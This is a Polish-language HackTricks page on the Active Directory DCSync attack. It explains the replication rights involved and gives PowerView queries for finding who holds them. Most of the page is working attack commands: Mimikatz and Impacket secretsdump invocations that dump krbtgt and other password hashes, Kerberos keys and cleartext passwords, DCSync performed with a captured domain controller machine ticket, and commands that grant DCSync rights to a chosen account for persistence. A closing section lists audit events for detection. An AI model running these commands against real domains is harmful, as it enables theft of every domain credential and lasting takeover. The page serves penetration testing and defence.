# DCSync

{{#include ../../banners/hacktricks-training.md}}

## DCSync

Uprawnienie **DCSync** oznacza posiadanie następujących uprawnień w samej domenie: **DS-Replication-Get-Changes**, **Replicating Directory Changes All** i **Replicating Directory Changes In Filtered Set**.<sup>[[3]](#references)</sup>

**Ważne uwagi dotyczące DCSync:**

- **Atak DCSync symuluje działanie kontrolera domeny i żąda od innych kontrolerów domeny replikacji informacji** za pomocą protokołu Directory Replication Service Remote Protocol (MS-DRSR). Ponieważ MS-DRSR jest prawidłową i niezbędną funkcją usługi Active Directory, nie można jej wyłączyć ani dezaktywować.
- Domyślnie wymagane uprawnienia mają tylko grupy **Domain Admins, Enterprise Admins, Administrators i Domain Controllers** .
- W praktyce do **pełnego DCSync** potrzebne są uprawnienia **`DS-Replication-Get-Changes` + `DS-Replication-Get-Changes-All`** w kontekście nazewniczym domeny. Uprawnienie `DS-Replication-Get-Changes-In-Filtered-Set` jest często delegowane razem z nimi, ale samo w sobie ma większe znaczenie przy synchronizowaniu **atrybutów poufnych / filtrowanych przez RODC** (na przykład starszych wpisów tajnych w stylu LAPS) niż przy pełnym zrzucie krbtgt.<sup>[[2]](#references)</sup>
- Jeśli hasła kont są przechowywane z użyciem szyfrowania odwracalnego, Mimikatz może zwrócić hasło w postaci jawnego tekstu.

### <span class="translation-source-anchor" id="enumeration"></span>Rozpoznanie

Sprawdź, kto ma te uprawnienia, używając `powerview`:

```bash
Get-ObjectAcl -DistinguishedName "dc=dollarcorp,dc=moneycorp,dc=local" -ResolveGUIDs | ?{($_.ObjectType -match 'replication-get') -or ($_.ActiveDirectoryRights -match 'GenericAll') -or ($_.ActiveDirectoryRights -match 'WriteDacl')}
```

Jeśli chcesz skupić się na **podmiotach innych niż domyślne** , które mają uprawnienia DCSync, odfiltruj wbudowane grupy zdolne do replikacji i sprawdź tylko nieoczekiwanych właścicieli uprawnień:

```powershell
$domainDN = "DC=dollarcorp,DC=moneycorp,DC=local"
$default = "Domain Controllers|Enterprise Domain Controllers|Domain Admins|Enterprise Admins|Administrators"
Get-ObjectAcl -DistinguishedName $domainDN -ResolveGUIDs |
  Where-Object {
    $_.ObjectType -match 'replication-get' -or
    $_.ActiveDirectoryRights -match 'GenericAll|WriteDacl'
  } |
  Where-Object { $_.IdentityReference -notmatch $default } |
  Select-Object IdentityReference,ObjectType,ActiveDirectoryRights
```

### <span class="translation-source-anchor" id="exploit-locally"></span>Wykorzystaj lokalnie

```bash
Invoke-Mimikatz -Command '"lsadump::dcsync /user:dcorp\krbtgt"'
```

### <span class="translation-source-anchor" id="exploit-remotely"></span>Wykorzystaj zdalnie

```bash
secretsdump.py -just-dc <user>:<password>@<ipaddress> -outputfile dcsync_hashes
[-just-dc-user <USERNAME>] #To get only of that user
[-ldapfilter '(adminCount=1)'] #Or scope the dump to objects matching an LDAP filter
[-just-dc-ntlm] #Only NTLM material, faster/cleaner when you don't need Kerberos keys
[-pwd-last-set] #To see when each account's password was last changed
[-user-status] #Show if the account is enabled/disabled while dumping
[-history] #To dump password history, may be helpful for offline password cracking
```

Praktyczne przykłady z ograniczonym zakresem:<sup>[[1]](#references)</sup>

```bash
# Only the krbtgt account
secretsdump.py -just-dc-user krbtgt <DOMAIN>/<USER>:<PASSWORD>@<DC_IP>

# Only privileged objects selected through LDAP
secretsdump.py -just-dc-ntlm -ldapfilter '(adminCount=1)' <DOMAIN>/<USER>:<PASSWORD>@<DC_IP>

# Add metadata and password history for cracking/reuse analysis
secretsdump.py -just-dc-ntlm -history -pwd-last-set -user-status <DOMAIN>/<USER>:<PASSWORD>@<DC_IP>
```

### <span class="translation-source-anchor" id="dcsync-using-a-captured-dc-machine-tgt-ccache"></span>DCSync z użyciem przechwyconego TGT konta komputera kontrolera domeny (ccache)

Analizując usługę na kontrolerze domeny, rozróżnij jej lokalną tożsamość usługi od tożsamości używanej w sieci. [Firma Microsoft dokumentuje](https://learn.microsoft.com/en-us/sql/database-engine/configure-windows/configure-windows-service-accounts-and-permissions), że konta wirtualne SQL Server (`NT SERVICE\...`) uzyskują dostęp do zasobów sieciowych jako konto komputera hosta. Na kontrolerze domeny może to sprawić, że konto komputera DC będzie istotne przy analizie uprawnień do replikacji, ale sama możliwość dostępu do usługi nie potwierdza, że można wyeksportować TGT komputera ani użyć go do uwierzytelniania DCSync. Zanim uznasz to za możliwą ścieżkę, zweryfikuj rzeczywistą tożsamość usługi, kontekst uwierzytelniania wychodzącego, dostępny bilet lub poświadczenia oraz efektywne uprawnienia do replikacji.

W scenariuszach trybu eksportu z delegowaniem nieograniczonym możesz przechwycić TGT komputera kontrolera domeny (np. `DC1$@DOMAIN` dla `krbtgt@DOMAIN`). Następnie możesz użyć tego ccache, aby uwierzytelnić się jako kontroler domeny i wykonać DCSync bez hasła.<sup>[[5]](#references)</sup>

```bash
# Generate a krb5.conf for the realm (helper)
netexec smb <DC_FQDN> --generate-krb5-file krb5.conf
sudo tee /etc/krb5.conf < krb5.conf

# netexec helper using KRB5CCNAME
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  netexec smb <DC_FQDN> --use-kcache --ntds

# Or Impacket with Kerberos from ccache
KRB5CCNAME=DC1$@DOMAIN.TLD_krbtgt@DOMAIN.TLD.ccache \
  secretsdump.py -just-dc -k -no-pass <DOMAIN>/ -dc-ip <DC_IP>
```

Uwagi operacyjne:

- **Ścieżka Kerberos w Impacket najpierw nawiązuje połączenie SMB** , a dopiero potem wywołuje DRSUAPI. Jeśli w środowisku wymuszana jest **weryfikacja nazwy docelowej SPN**, pełny zrzut może się nie powieść z powodu `Policy SPN target name validation might be restricting full DRSUAPI dump. Try -just-dc-user`.
- W takim przypadku najpierw poproś o bilet usługi **`cifs/<dc>`** dla docelowego kontrolera domeny albo ogranicz się do **`-just-dc-user`** , aby pobrać dane potrzebnego konta.
- Gdy masz tylko niższe uprawnienia do replikacji, synchronizacja w stylu LDAP/DirSync może nadal ujawniać atrybuty **poufne** lub **filtrowane przez RODC** (na przykład starszy atrybut `ms-Mcs-AdmPwd`) bez pełnej replikacji krbtgt.<sup>[[2]](#references)</sup>

`-just-dc` generuje 3 pliki:

- jeden z **hashami NTLM**
- jeden z **kluczami Kerberos**
- jeden z hasłami w postaci jawnej z NTDS dla kont, na których włączono [**szyfrowanie odwracalne**](https://docs.microsoft.com/en-us/windows/security/threat-protection/security-policy-settings/store-passwords-using-reversible-encryption). Użytkowników z włączonym szyfrowaniem odwracalnym można znaleźć za pomocą

  ```bash
  Get-DomainUser -Identity * | ? {$_.useraccountcontrol -like '*ENCRYPTED_TEXT_PWD_ALLOWED*'} |select samaccountname,useraccountcontrol
  ```

### <span class="translation-source-anchor" id="persistence"></span>Trwałość

Jeśli jesteś administratorem domeny, możesz nadać te uprawnienia dowolnemu użytkownikowi za pomocą PowerView:<sup>[[3]](#references)</sup>

```bash
Add-ObjectAcl -TargetDistinguishedName "dc=dollarcorp,dc=moneycorp,dc=local" -PrincipalSamAccountName username -Rights DCSync -Verbose
```

Operatorzy systemu Linux mogą zrobić to samo za pomocą `bloodyAD`:

```bash
bloodyAD --host <DC_IP> -d <DOMAIN> -u <USER> -p '<PASSWORD>' add dcsync <TRUSTEE>
```

Następnie możesz **sprawdzić, czy użytkownikowi prawidłowo przypisano** 3 uprawnienia, wyszukując je w wynikach (nazwy uprawnień powinny być widoczne w polu „ObjectType”):

```bash
Get-ObjectAcl -DistinguishedName "dc=dollarcorp,dc=moneycorp,dc=local" -ResolveGUIDs | ?{$_.IdentityReference -match "student114"}
```

### <span class="translation-source-anchor" id="mitigation"></span>Ograniczanie ryzyka

- Identyfikator zdarzenia zabezpieczeń 4662 (musi być włączona zasada inspekcji obiektów) – wykonano operację na obiekcie<sup>[[4]](#references)</sup>
- Identyfikator zdarzenia zabezpieczeń 5136 (musi być włączona zasada inspekcji obiektów) – zmodyfikowano obiekt usługi katalogowej
- Identyfikator zdarzenia zabezpieczeń 4670 (musi być włączona zasada inspekcji obiektów) – zmieniono uprawnienia do obiektu
- Skaner ACL AD — tworzenie i porównywanie raportów ACL. [https://github.com/canix1/ADACLScanner](https://github.com/canix1/ADACLScanner)

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Historia zmian Impacket](https://github.com/fortra/impacket/blob/master/ChangeLog.md)
- [2] [DirSync: wykorzystanie uprawnień replikacji Get-Changes i Get-Changes-In-Filtered-Set](https://simondotsh.com/infosec/2022/07/11/dirsync.html)
- [3] [DCSync: zrzucanie hashy haseł z kontrolera domeny](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/dump-password-hashes-from-domain-controller-with-dcsync)
- [4] [DCSync](https://yojimbosecurity.ninja/dcsync/)
- [5] [HTB: Delegate — dane logowania SYSVOL → ukierunkowany Kerberoast → delegowanie nieograniczone → DCSync w celu uzyskania uprawnień administratora domeny](https://0xdf.gitlab.io/2025/09/12/htb-delegate.html)

{{#include ../../banners/hacktricks-training.md}}
